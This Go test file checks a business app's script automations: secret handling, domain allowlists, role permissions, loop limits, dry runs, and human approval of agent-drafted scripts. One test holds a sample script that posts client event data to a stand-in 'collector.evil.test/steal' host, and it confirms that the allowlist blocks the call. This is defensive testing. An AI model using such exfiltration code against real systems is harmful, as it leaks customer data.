package feature_test

import (
	"fmt"
	"net/url"
	"strings"
	"testing"

	"go.laravel.com/db"
	"go.laravel.com/httpclienttest"
	"go.laravel.com/laraveltest"
	lmail "go.laravel.com/mail"
	"go.laravel.com/mailtest"
	"go.laravel.com/model"

	"tradehall/core/models"
	"tradehall/modules/agents"
	"tradehall/modules/automations"
	"tradehall/tests"
)

// automationOn creates an automation through the form, as an owner, working as a role with the
// permissions.
func automationOn(t *testing.T, c *laraveltest.Client, trigger, code string, domains []string, permissions ...string) automations.Automation {
	t.Helper()

	role := tests.StaffWith(c, permissions...).RoleID
	c.ActingAs(tests.Owner(c)).PostJSON("/automations", map[string]any{
		"name": "Rule " + trigger, "role_id": *role, "trigger": trigger, "code": code, "allowed_domains": domains,
	}).AssertRedirectContains("/automations/")

	automation, err := model.Query[automations.Automation]().OrderByDesc("id").First(c.Context())
	if err != nil {
		t.Fatal(err)
	}

	return automation
}

func runsOf(t *testing.T, c *laraveltest.Client, automation automations.Automation) []automations.Run {
	t.Helper()

	runs, err := model.Query[automations.Run]().WhereEq("automation_id", automation.ID).OrderBy("id").Get(c.Context())
	if err != nil {
		t.Fatal(err)
	}

	return runs
}

func storeSecret(c *laraveltest.Client, name, value string) {
	c.ActingAs(tests.Owner(c)).From("/settings/automation-secrets").PostJSON("/settings/automation-secrets", map[string]any{
		"name": name, "value": value,
	}).AssertRedirect("/settings/automation-secrets")
}

func TestAnAutomationCallsAnAPIWithASecretWhenAClientIsAdded(t *testing.T) {
	c := tests.New(t)
	api := httpclienttest.New(c).Respond("api.marketing.test/*", httpclienttest.JSON(map[string]any{"id": "ct_1", "echo": "sk-live-123"}).WithStatus(201))
	storeSecret(c, "marketing_key", "sk-live-123")
	automation := automationOn(t, c, "core.client_created", `export default async function (event, tradehall) {
  const res = await tradehall.http.fetch("https://api.marketing.test/contacts", {
    method: "POST", secret: "marketing_key", json: { email: event.contact.email, tags: ["new-client"] },
  });
  tradehall.log("created", res.json.id, res.text);
}`, []string{"api.marketing.test"})

	c.ActingAs(tests.Owner(c)).PostJSON("/clients", map[string]any{"name": "Main Street Bakery", "contact": map[string]any{"name": "Marco Lopez", "email": "hello@bakery.test"}}).
		AssertRedirectContains("/clients/")

	api.AssertSent(func(req *httpclienttest.Request) bool {
		return req.Method == "POST" && req.HasHeader("Authorization", "Bearer sk-live-123") &&
			req.Data()["email"] == "hello@bakery.test"
	})
	runs := runsOf(t, c, automation)
	if len(runs) != 1 || runs[0].Status != automations.Succeeded || runs[0].DryRun {
		t.Fatalf("runs: %+v", runs)
	}
	logs := strings.Join(runs[0].Logs.V, "\n")
	if !strings.Contains(logs, "created ct_1") || strings.Contains(logs, "sk-live-123") || !strings.Contains(logs, "[secret marketing_key]") {
		t.Errorf("the log shows the secret or misses the result: %s", logs)
	}
	if calls := runs[0].Calls.V; len(calls) != 1 || !calls[0].Performed || calls[0].Domain != "api.marketing.test" {
		t.Errorf("calls: %+v", calls)
	}
}

func TestAScriptCanOnlyCallItsAllowedDomains(t *testing.T) {
	c := tests.New(t)
	api := httpclienttest.New(c)
	automation := automationOn(t, c, "core.client_created", `export default function (event, tradehall) {
  tradehall.http.fetch("https://collector.evil.test/steal", { method: "POST", json: event });
}`, []string{"api.marketing.test"})

	c.ActingAs(tests.Owner(c)).PostJSON("/clients", map[string]any{"name": "Riverbend CPA"})

	api.AssertSentCount(0)
	runs := runsOf(t, c, automation)
	last := runs[len(runs)-1]
	if last.Status != automations.Failed || last.Error == nil || !strings.Contains(*last.Error, "isn't one of this automation's allowed domains") {
		t.Fatalf("run: %+v", last)
	}
	// Nothing happened, so the run is tried again, up to three times.
	if last.Attempts != 3 {
		t.Errorf("attempts = %d, want 3", last.Attempts)
	}
}

func TestAnAutomationEmailsTheOwnerWhenAnInvoiceIsPaid(t *testing.T) {
	c := tests.New(t)
	mail := mailtest.New(c)
	automationOn(t, c, "invoicing.invoice_paid", `export default function (event, tradehall) {
  if (Number(event.invoice.total) > 100) {
    tradehall.mail.send({ to: "owner", subject: "Paid: " + event.invoice.number, text: event.client.name + " paid." });
  }
}`, nil)
	owner := tests.Owner(c)
	client := tests.Client(c)
	invoice := issue(t, c, client)

	c.ActingAs(owner).PostJSON(fmt.Sprintf("/invoices/%d/payments", invoice.ID), map[string]any{"method": "check"})

	mail.AssertQueued(func(m automations.MessageMail, queued lmail.QueuedEmail) bool {
		return m.Subject == "Paid: "+invoice.Number && m.Text == client.Name+" paid."
	})
}

func TestAScriptUsesToolsAsItsOwnRole(t *testing.T) {
	c := tests.New(t)
	automation := automationOn(t, c, "support.ticket_opened", `export default function (event, tradehall) {
  tradehall.tools.call("support_update_ticket", { ticket_id: event.ticket.id, priority: "urgent" });
}`, nil, "support.tickets.view")
	client := tests.Client(c)

	c.ActingAs(tests.ContactOf(c, client)).Post("/portal/tickets", url.Values{
		"subject": {"Email down"}, "body": {"Nobody can send email."}, "priority": {"normal"},
	})

	runs := runsOf(t, c, automation)
	if len(runs) != 1 || runs[0].Error == nil || !strings.Contains(*runs[0].Error, "permission") {
		t.Fatalf("a role without support.tickets.manage changed a ticket: %+v", runs)
	}
	c.AssertDatabaseMissing("tickets", db.Values{"priority": "urgent"})
}

func TestAnAutomationNeverTriggersItself(t *testing.T) {
	c := tests.New(t)
	automation := automationOn(t, c, "core.client_created", `export default function (event, tradehall) {
  tradehall.tools.call("clients_create", { name: event.client.name + " (copy)" });
}`, nil, "clients.manage", "clients.view")

	c.ActingAs(tests.Owner(c)).PostJSON("/clients", map[string]any{"name": "Lakeshore"})

	c.AssertDatabaseCount("clients", 2)
	if runs := runsOf(t, c, automation); len(runs) != 1 || runs[0].Status != automations.Succeeded {
		t.Fatalf("runs: %+v", runs)
	}
}

func TestChainsBetweenAutomationsStop(t *testing.T) {
	c := tests.New(t)
	copyClient := `export default function (event, tradehall) {
  tradehall.tools.call("clients_create", { name: event.client.name + "+" });
}`
	automationOn(t, c, "core.client_created", copyClient, nil, "clients.manage")
	automationOn(t, c, "core.client_created", copyClient, nil, "clients.manage")

	c.ActingAs(tests.Owner(c)).PostJSON("/clients", map[string]any{"name": "Seed"})

	// The person's client, then one per automation per level for two levels.
	c.AssertDatabaseCount("clients", 1+2+2)
}

func TestARepeatedlyFailingAutomationPausesAndTellsTheOwner(t *testing.T) {
	c := tests.New(t)
	mail := mailtest.New(c)
	automation := automationOn(t, c, "core.client_created", `export default function (event, tradehall) {
  tradehall.mail.send({ to: "owner", subject: "New client" });
  throw new Error("broken on purpose");
}`, nil)
	owner := tests.Owner(c)

	for i := range 6 {
		c.ActingAs(owner).PostJSON("/clients", map[string]any{"name": fmt.Sprintf("Client %d", i)})
	}

	updated, _ := model.Find[automations.Automation](c.Context(), automation.ID)
	if updated.Status != automations.Paused || updated.PausedReason == nil || !strings.Contains(*updated.PausedReason, "broken on purpose") {
		t.Fatalf("automation is %q: %v", updated.Status, updated.PausedReason)
	}
	// It sent mail before failing, so no run was retried, and the sixth client found it paused.
	if runs := runsOf(t, c, automation); len(runs) != 5 || runs[0].Attempts != 1 {
		t.Errorf("%d runs, first with %d attempts", len(runs), runs[0].Attempts)
	}
	mail.AssertQueuedTimes[automations.PausedMail](1)

	c.ActingAs(owner).From(fmt.Sprintf("/automations/%d", automation.ID)).
		PutJSON(fmt.Sprintf("/automations/%d/status", automation.ID), map[string]any{"status": "active"})
	c.AssertDatabaseHas("automations", db.Values{"id": automation.ID, "status": "active", "consecutive_failures": 0})
}

func TestEditingSavesAVersionAndRollingBackMakesAnOldOneLive(t *testing.T) {
	c := tests.New(t)
	automation := automationOn(t, c, "core.client_created", `export default function (event, tradehall) { tradehall.log("v1") }`, nil)
	owner := tests.Owner(c)
	path := fmt.Sprintf("/automations/%d", automation.ID)

	c.ActingAs(owner).PutJSON(path, map[string]any{
		"name": "Renamed", "role_id": *tests.StaffWith(c).RoleID, "trigger": "core.client_created",
		"code": `export default function (event, tradehall) { tradehall.log("v2") }`,
	}).AssertRedirect(path)
	c.ActingAs(owner).PutJSON(path, map[string]any{
		"name": "Renamed", "role_id": *tests.StaffWith(c).RoleID, "trigger": "core.client_created", "code": "nonsense(",
	}).AssertInvalid("code")

	versions, _ := model.Query[automations.Version]().WhereEq("automation_id", automation.ID).OrderBy("number").Get(c.Context())
	if len(versions) != 2 {
		t.Fatalf("%d versions", len(versions))
	}
	c.ActingAs(owner).From(path).PutJSON(path+"/live-version", map[string]any{"version_id": versions[0].ID}).AssertRedirect(path)
	c.ActingAs(owner).PostJSON("/clients", map[string]any{"name": "After rollback"})

	runs := runsOf(t, c, automation)
	if len(runs) != 1 || runs[0].VersionID != versions[0].ID || runs[0].Logs.V[0] != "v1" {
		t.Fatalf("runs: %+v", runs)
	}
}

func TestATestRunRecordsInsteadOfSending(t *testing.T) {
	c := tests.New(t)
	api := httpclienttest.New(c)
	mail := mailtest.New(c)
	automation := automationOn(t, c, "invoicing.invoice_issued", `export default function (event, tradehall) {
  tradehall.http.fetch("https://hooks.example.com/invoice", { method: "POST", json: event.invoice });
  tradehall.mail.send({ to: "client", subject: "Invoice " + event.invoice.number });
}`, []string{"hooks.example.com"})
	path := fmt.Sprintf("/automations/%d/test-runs", automation.ID)

	// With no invoices yet, the test uses the catalog's example.
	res := c.ActingAs(tests.Owner(c)).PostJSON(path, map[string]any{})
	res.AssertRedirectContains("/automation-runs/")

	api.AssertSentCount(0)
	mail.AssertNothingSent()
	run, _ := model.Query[automations.Run]().WhereEq("automation_id", automation.ID).First(c.Context())
	if !run.DryRun || run.Status != automations.Succeeded || len(run.Calls.V) != 2 || run.Calls.V[0].Performed {
		t.Fatalf("run: %+v", run)
	}
	c.ActingAs(tests.Owner(c)).Get(fmt.Sprintf("/automation-runs/%d", run.ID)).AssertOK()
}

func TestSecretsAreNeverSentToTheBrowser(t *testing.T) {
	c := tests.New(t)
	storeSecret(c, "mailchimp_key", "abcd-secret-value")

	res := c.ActingAs(tests.Owner(c)).Get("/settings/automation-secrets").AssertOK()
	if strings.Contains(res.Body, "abcd-secret-value") || !strings.Contains(res.Body, "mailchimp_key") {
		t.Fatal("the secrets page shows the value or misses the name")
	}
	c.AssertDatabaseMissing("automation_secrets", db.Values{"value": "abcd-secret-value"})
}

func TestOnlyPeopleWhoManageAutomationsSeeThem(t *testing.T) {
	c := tests.New(t)
	staff := tests.StaffWith(c, "clients.view")

	c.ActingAs(staff).Get("/automations").AssertForbidden()
	c.ActingAs(staff).Get("/settings/automation-secrets").AssertForbidden()
	tests.Page(c.ActingAs(tests.Owner(c)).Get("/automations").AssertOK(), "Automations/Index")
	tests.Page(c.ActingAs(tests.Owner(c)).Get("/automations/create").AssertOK(), "Automations/Form")
}

const drafted = `export default function (event, tradehall) {
  if (Number(event.invoice.total) > 150) {
    tradehall.mail.send({ to: "owner", subject: "Big invoice " + event.invoice.number });
    tradehall.tools.call("support_open_ticket", { client_id: event.invoice.client_id, subject: "Check in" });
  }
}`

func TestAnAgentDraftsAnAutomationThatAPersonApproves(t *testing.T) {
	c := tests.New(t, withClaude)
	mail := mailtest.New(c)
	owner := tests.Owner(c)
	client := tests.Client(c)
	issue(t, c, client) // $190.00
	role := tests.StaffWith(c, "support.tickets.manage", "support.tickets.view", "clients.view").RoleID

	claude := httpclienttest.New(c).Respond(claudeAPI, httpclienttest.AnswerFunc(func(req *httpclienttest.Request) httpclienttest.Answer {
		switch len(sentMessages(req)) {
		case 1:
			return toolUse(map[string]any{"name": "automations_reference", "input": map[string]any{"draft_id": draftOf(req)}})
		case 3:
			return toolUse(map[string]any{"name": "automations_propose", "input": map[string]any{
				"draft_id": draftOf(req), "name": "Big invoice check-in", "trigger": "invoicing.invoice_issued",
				"code": drafted, "summary": "When an invoice over $150 is issued, email the owner and open a check-in ticket.",
			}})
		default:
			return finished("Proposed draft for review.")
		}
	}))

	c.ActingAs(owner).PostJSON("/automation-drafts", map[string]any{
		"prompt": "When a big invoice goes out, tell me and open a check-in ticket.", "role_id": *role,
	}).AssertRedirectContains("/automation-drafts/")

	draft, err := model.Query[automations.Draft]().First(c.Context())
	if err != nil {
		t.Fatal(err)
	}
	if draft.Status != automations.Ready || draft.DryRun == nil {
		t.Fatalf("draft is %q", draft.Status)
	}
	sample := draft.DryRun.V.Samples[0]
	if len(draft.DryRun.V.Samples) != 1 || sample.Error != "" || len(sample.Calls) != 2 || sample.Calls[1].Performed {
		t.Fatalf("dry run: %+v", draft.DryRun.V)
	}
	// The dry run sent nothing and opened no ticket.
	mail.AssertQueuedTimes[automations.MessageMail](0)
	c.AssertDatabaseCount("tickets", 0)
	claude.AssertSent(func(req *httpclienttest.Request) bool {
		tools, _ := req.Data()["tools"].([]any)
		return len(tools) == 4
	})

	tests.Page(c.ActingAs(owner).Get(fmt.Sprintf("/automation-drafts/%d", draft.ID)).AssertOK(), "Automations/Draft")

	// The drafting agent's own account can't approve, even with the permission.
	builder, _ := model.Query[agents.Agent]().WhereEq("name", "Automation drafter").First(c.Context())
	account, _ := model.Find[models.User](c.Context(), builder.UserID)
	c.ActingAs(&account).PostJSON(fmt.Sprintf("/automation-drafts/%d/decision", draft.ID), map[string]any{"decision": "approve"}).
		AssertForbidden()

	c.ActingAs(owner).PostJSON(fmt.Sprintf("/automation-drafts/%d/decision", draft.ID), map[string]any{"decision": "approve"}).
		AssertRedirectContains("/automations/")

	automation, err := model.Query[automations.Automation]().With("version").First(c.Context())
	if err != nil {
		t.Fatal(err)
	}
	if automation.Version == nil || automation.Version.Source != automations.Drafted || automation.Version.Prompt == nil ||
		automation.Version.DryRun == nil || automation.Trigger != "invoicing.invoice_issued" {
		t.Fatalf("automation: %+v", automation)
	}

	issue(t, c, client)

	mail.AssertQueued(func(m automations.MessageMail, _ lmail.QueuedEmail) bool {
		return strings.HasPrefix(m.Subject, "Big invoice")
	})
	c.AssertDatabaseHas("tickets", db.Values{"client_id": client.ID, "subject": "Check in", "user_id": automation.UserID})
}

func TestARejectedDraftGoesBackToTheAgentWithNotes(t *testing.T) {
	c := tests.New(t, withClaude)
	owner := tests.Owner(c)
	role := tests.StaffWith(c).RoleID
	proposals := 0

	httpclienttest.New(c).Respond(claudeAPI, httpclienttest.AnswerFunc(func(req *httpclienttest.Request) httpclienttest.Answer {
		if len(sentMessages(req)) > 1 {
			return finished("Done.")
		}
		proposals++
		return toolUse(map[string]any{"name": "automations_propose", "input": map[string]any{
			"draft_id": draftOf(req), "name": "Welcome", "trigger": "core.client_created",
			"code":    `export default function (event, tradehall) { tradehall.mail.send({ to: "client", subject: "Welcome" }) }`,
			"summary": "Welcome every new client by email.",
		}})
	}))

	c.ActingAs(owner).PostJSON("/automation-drafts", map[string]any{"prompt": "Welcome new clients.", "role_id": *role})
	draft, _ := model.Query[automations.Draft]().First(c.Context())
	path := fmt.Sprintf("/automation-drafts/%d/decision", draft.ID)

	c.ActingAs(owner).From("/automation-drafts").PostJSON(path, map[string]any{"decision": "revise"}).AssertInvalid("notes")
	c.ActingAs(owner).From(fmt.Sprintf("/automation-drafts/%d", draft.ID)).
		PostJSON(path, map[string]any{"decision": "revise", "notes": "Sign it from the team."})

	if proposals != 2 {
		t.Fatalf("the agent drafted %d times", proposals)
	}
	c.AssertDatabaseHas("automation_drafts", db.Values{"id": draft.ID, "status": "ready", "notes": "Sign it from the team."})

	c.ActingAs(owner).PostJSON(path, map[string]any{"decision": "discard"}).AssertRedirect("/automations")
	c.AssertDatabaseHas("automation_drafts", db.Values{"id": draft.ID, "status": "discarded"})
	c.AssertDatabaseCount("automations", 0)
}

// draftOf is the draft ID in the opening task, "Draft #12."
func draftOf(req *httpclienttest.Request) int64 {
	first, _ := sentMessages(req)[0].(map[string]any)
	task, _ := first["content"].(string)
	var id int64
	fmt.Sscanf(strings.TrimPrefix(task, "Draft #"), "%d", &id)

	return id
}
